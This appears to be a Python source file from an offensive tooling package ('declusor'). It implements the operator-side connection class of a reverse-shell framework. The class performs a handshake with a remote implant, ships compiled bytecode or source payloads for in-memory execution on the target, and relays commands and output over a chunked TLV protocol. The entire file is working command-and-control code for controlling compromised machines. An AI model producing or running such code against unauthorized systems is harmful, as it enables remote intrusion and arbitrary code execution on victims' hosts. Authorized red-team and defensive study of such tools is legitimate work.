"""Python reverse-shell client connection implementing the chunked TLV binary protocol."""

import json
from collections.abc import Generator, Mapping
from types import MappingProxyType
from typing import Final

from declusor import config, contract, util

__all__ = [
    "PySocketConnection",
]

_FRAMING_LABEL: Final[str] = "chunked_tlv"
_LIBRARIES_FILENAME: Final[str] = "<libraries>"
_REMOTE_FILENAME: Final[str] = "<remote>"
_COMMAND_WAIT_TIMEOUT_SECONDS: Final[float] = 0.1


class PySocketConnection(contract.IConnection):
    """``IConnection`` implementation for a Python-socket reverse-shell client."""

    def __init__(
        self,
        transport: contract.ITransport,
        renderer: contract.IOperationRenderer,
        files: contract.IImplantProcessor,
        /,
        *,
        expected_ack: bytes = util.hash_sha256(config.DEFAULT_CLIENT_ACK_SEED),
        timeout: float | None = config.DEFAULT_CONNECTION_TIMEOUT,
        max_tlv_frame_size: int = config.MAX_TLV_FRAME_SIZE,
    ) -> None:
        """Initialize a new Python-socket client connection.

        Args:
            transport: Underlying byte-stream transport connected to the remote client.
            renderer: Operation renderer for command syntax formatting.
            files: Implant processor for resolving and loading client libraries and modules.
            expected_ack: Non-empty client acknowledgment byte token verifying handshake.
            timeout: Optional transport I/O timeout in seconds.
            max_tlv_frame_size: Positive maximum allowed TLV frame payload size in bytes.

        Raises:
            TypeError: If any required collaborator is ``None``.
            ValueError: If ``expected_ack`` is empty or ``max_tlv_frame_size`` is not positive.
        """

        if transport is None:
            raise TypeError("PySocketConnection: 'transport' cannot be None.")

        if renderer is None:
            raise TypeError("PySocketConnection: 'renderer' cannot be None.")

        if files is None:
            raise TypeError("PySocketConnection: 'files' cannot be None.")

        if not expected_ack:
            raise ValueError("PySocketConnection: 'expected_ack' cannot be empty.")

        if max_tlv_frame_size <= 0:
            raise ValueError(f"max_tlv_frame_size must be positive, got {max_tlv_frame_size}.")

        self._renderer = renderer
        self._files = files
        self._transport = transport
        self._expected_ack = expected_ack
        self._max_tlv_frame_size = max_tlv_frame_size
        self._state = contract.ConnectionState.CREATED
        self._client_runtime: Mapping[str, object] | None = None
        self._is_bytecode_compatible = False
        self._active_commands = 0
        self._command_ready = util.TaskEvent()
        self._lock = util.TaskLock()

        if timeout is not None:
            self._transport.timeout = util.validate_timeout(timeout, allow_zero=True, label="Timeout")

    @property
    def state(self) -> contract.ConnectionState:
        """Current lifecycle state of the connection."""

        return self._state

    @property
    def client_runtime(self) -> Mapping[str, object] | None:
        """Client runtime metadata negotiated during handshake, if available."""

        return self._client_runtime

    @property
    def is_bytecode_compatible(self) -> bool:
        """Whether the remote agent's Python bytecode format matches the server."""

        return self._is_bytecode_compatible

    @property
    def is_idle(self) -> bool:
        """Whether connection has completed all pending commands and is ready for new input."""

        with self._lock:
            return self._active_commands == 0

    @property
    def renderer(self) -> contract.IOperationRenderer:
        """The command syntax renderer."""

        return self._renderer

    @property
    def peer_address(self) -> str:
        """Remote peer endpoint delegated from the underlying transport."""

        return self._transport.peer_address

    @property
    def local_address(self) -> str:
        """Local bound endpoint delegated from the underlying transport."""

        return self._transport.local_address

    @property
    def metadata(self) -> Mapping[str, str]:
        """Protocol and negotiated Python runtime metadata for this connection."""

        info: dict[str, str] = {
            "Framing": _FRAMING_LABEL,
            "Bytecode Mode": "bytecode" if self._is_bytecode_compatible else "source",
        }

        if self._client_runtime is not None:
            implementation = str(self._client_runtime.get("implementation", "Python"))
            raw_version = self._client_runtime.get("version")

            if isinstance(raw_version, list) and raw_version:
                version_str = ".".join(str(part) for part in raw_version)
                info["Python Runtime"] = f"{implementation} {version_str}"
            else:
                info["Python Runtime"] = implementation

        return MappingProxyType(info)

    @property
    def timeout(self) -> float | None:
        """Current transport timeout in seconds."""

        return self._transport.timeout

    @timeout.setter
    def timeout(self, value: float | None) -> None:
        """Set the underlying transport timeout."""

        self._transport.timeout = value

    def prepare_libraries_payload(self) -> bytes:
        """Prepare the standard library bundle in the negotiated encoding.

        If the remote agent is bytecode-compatible, compiles the concatenated
        libraries and serializes them using marshal. Otherwise, encodes the raw
        libraries as UTF-8 source code for target-side in-memory compilation.

        Raises:
            config.ConnectionError: If library compilation fails with ``SyntaxError``.
        """

        raw_libraries = b"\n\n".join(self._files.load_all_libraries().values())
        libraries_source = raw_libraries.decode("utf-8", errors="replace")

        if self._is_bytecode_compatible:
            try:
                return util.lang.python.compile_and_serialize(libraries_source, _LIBRARIES_FILENAME)
            except SyntaxError as error:
                raise config.ConnectionError(f"Failed to compile standard libraries ({_LIBRARIES_FILENAME}): {error}") from error

        return libraries_source.encode("utf-8")

    def send_python_payload(self, source: str, filename: str = _REMOTE_FILENAME) -> None:
        """Send a Python payload in the negotiated encoding.

        Raises:
            config.ConnectionError: If bytecode compilation fails with ``SyntaxError``.
        """

        if self._is_bytecode_compatible:
            try:
                payload = util.lang.python.compile_and_serialize(source, filename)
            except SyntaxError as error:
                raise config.ConnectionError(f"Failed to compile Python payload ({filename}): {error}") from error

            self.write(payload)
            return

        self.write(source.encode("utf-8"))

    def handshake(self) -> None:
        """Perform the Python agent initialization handshake.

        Negotiates Python bytecode compatibility with the remote client, transmits
        the library bundle in the negotiated encoding, and verifies the client ACK
        in constant time. Closes the connection on any failure.

        Raises:
            config.ConnectionError: If connection state disallows handshake.
            config.ConnectionHandshakeError: If transport setup, metadata, libraries, or ACK fails.
        """

        self.ensure_can_handshake()
        self._state = contract.ConnectionState.INITIALIZING

        try:
            self._transport.establish()
        except config.ConnectionError as error:
            self.close()
            raise config.ConnectionHandshakeError("Failed establishing transport session.", expected_ack=self._expected_ack) from error

        self._receive_client_metadata()

        try:
            libraries_payload = self.prepare_libraries_payload()
            self.write(libraries_payload)
        except (config.ConnectionClosed, config.ConnectionTimeoutError, config.ConnectionError) as error:
            self.close()
            raise config.ConnectionHandshakeError(str(error), expected_ack=self._expected_ack) from error

        self._verify_client_ack()

        self._state = contract.ConnectionState.CONNECTED

        with self._lock:
            self._active_commands = 0
            self._command_ready.clear()

    def write(self, data: bytes, /) -> None:
        """Send a command payload to the remote Python agent over the STDIN channel."""

        self.write_frame(config.ChannelType.STDIN, data)

    def write_frame(self, channel: config.ChannelType | int, data: bytes, /) -> None:
        """Send a TLV-framed payload on a specific channel to the remote Python agent.

        Raises:
            config.ConnectionClosed: If the underlying transport is closed or disconnects.
            config.ConnectionTimeoutError: If writing times out.
            config.ConnectionError: On general transport write failure.
            ValueError: If payload exceeds ``max_tlv_frame_size``.
        """

        self.ensure_can_perform_io()
        frame = util.pack_tlv_frame(int(channel), data, max_size=self._max_tlv_frame_size)

        try:
            self._transport.write(frame)
        except config.ConnectionClosed:
            self.close()
            raise
        except config.ConnectionTimeoutError:
            raise
        except config.ConnectionError as error:
            raise config.ConnectionError(f"Failed to write to connection: {error}") from error

        if channel == config.ChannelType.STDIN:
            with self._lock:
                self._active_commands += 1
                self._command_ready.set()

    def read(self) -> Generator[bytes, None, None]:
        """Stream response chunks from the Python agent until a ``PROCESS_EXIT`` frame."""

        self.ensure_can_perform_io()

        with self._lock:
            has_command = self._active_commands > 0

        if not has_command:
            self._command_ready.wait(timeout=_COMMAND_WAIT_TIMEOUT_SECONDS)
            self.ensure_can_perform_io()

            with self._lock:
                has_command = self._active_commands > 0

            if not has_command:
                return

        with self._lock:
            if self._active_commands > 0:
                self._active_commands -= 1

                if self._active_commands == 0:
                    self._command_ready.clear()

        has_received_frame = False

        while True:
            try:
                first_chunk = self._transport.read(util.TLV_HEADER_SIZE)
            except config.ConnectionTimeoutError:
                if has_received_frame:
                    self.close()
                else:
                    with self._lock:
                        self._active_commands += 1
                        self._command_ready.set()
                raise
            except (config.ConnectionClosed, config.ConnectionError) as error:
                self.close()
                raise config.ConnectionClosed(f"Connection interrupted during read: {error}") from error

            if not first_chunk:
                self.close()
                raise config.ConnectionClosed("Connection interrupted during read: EOF before TLV header.")

            if len(first_chunk) < util.TLV_HEADER_SIZE:
                try:
                    header = first_chunk + self._transport.read_exact(util.TLV_HEADER_SIZE - len(first_chunk))
                except config.ConnectionTimeoutError:
                    self.close()
                    raise
                except (config.ConnectionClosed, config.ConnectionError) as error:
                    self.close()
                    raise config.ConnectionClosed(f"Connection interrupted during read: {error}") from error
            else:
                header = first_chunk

            try:
                channel, length = util.unpack_tlv_header(header, max_size=self._max_tlv_frame_size)
            except ValueError as error:
                self.close()
                raise config.ConnectionClosed(str(error)) from error

            if channel == config.ChannelType.PROCESS_EXIT:
                if length > 0:
                    try:
                        self._transport.read_exact(length)
                    except config.ConnectionTimeoutError:
                        self.close()
                        raise
                    except (config.ConnectionClosed, config.ConnectionError) as error:
                        self.close()
                        raise config.ConnectionClosed(f"Connection interrupted reading exit frame: {error}") from error

                return

            has_received_frame = True

            if length == 0:
                continue

            try:
                payload = self._transport.read_exact(length)
            except config.ConnectionTimeoutError:
                self.close()
                raise
            except (config.ConnectionClosed, config.ConnectionError) as error:
                self.close()
                raise config.ConnectionClosed(f"Connection interrupted reading payload: {error}") from error

            if channel in (config.ChannelType.STDOUT, config.ChannelType.STDERR):
                yield payload

    def close(self) -> None:
        """Close the underlying transport idempotently."""

        if self.is_closed:
            return

        self._state = contract.ConnectionState.CLOSED

        with self._lock:
            self._command_ready.set()

        self._transport.close()

    def _receive_client_metadata(self) -> None:
        """Read and parse the client runtime metadata TLV frame."""

        try:
            header = self._transport.read_exact(util.TLV_HEADER_SIZE)
            channel, length = util.unpack_tlv_header(header, max_size=self._max_tlv_frame_size)

            if channel != int(config.ChannelType.STDOUT):
                raise ValueError(f"Expected STDOUT metadata channel ({int(config.ChannelType.STDOUT)}), got {channel}.")

            raw_meta = self._transport.read_exact(length) if length > 0 else b"{}"
            metadata = json.loads(raw_meta.decode("utf-8", errors="replace"))

            if isinstance(metadata, dict):
                self._client_runtime = metadata
                self._is_bytecode_compatible = util.lang.python.check_bytecode_compatibility(
                    metadata.get("magic", ""),
                    metadata.get("version", []),
                    metadata.get("implementation", "CPython"),
                )
            else:
                self._is_bytecode_compatible = False
        except (config.ConnectionClosed, config.ConnectionTimeoutError, config.ConnectionError) as error:
            self.close()
            raise config.ConnectionHandshakeError(
                "Failed reading client runtime metadata during handshake.",
                expected_ack=self._expected_ack,
            ) from error
        except (json.JSONDecodeError, UnicodeDecodeError, TypeError, ValueError) as error:
            self.close()
            raise config.ConnectionHandshakeError(
                "Invalid client runtime metadata during handshake.",
                expected_ack=self._expected_ack,
            ) from error

    def _verify_client_ack(self) -> None:
        """Read and verify the client acknowledgment token in constant time."""

        expected_ack = self._expected_ack

        try:
            received_ack = self._transport.read_exact(len(expected_ack))

            if not util.constant_time_equals(received_ack, expected_ack):
                self.close()
                raise config.ConnectionHandshakeError(
                    "Invalid client ACK during session initialization.",
                    expected_ack=expected_ack,
                    received_ack=received_ack,
                )
        except config.ConnectionHandshakeError:
            raise
        except (config.ConnectionClosed, config.ConnectionTimeoutError, config.ConnectionError) as error:
            self.close()
            raise config.ConnectionHandshakeError(
                "Failed waiting for client ACK during session initialization.",
                expected_ack=expected_ack,
            ) from error
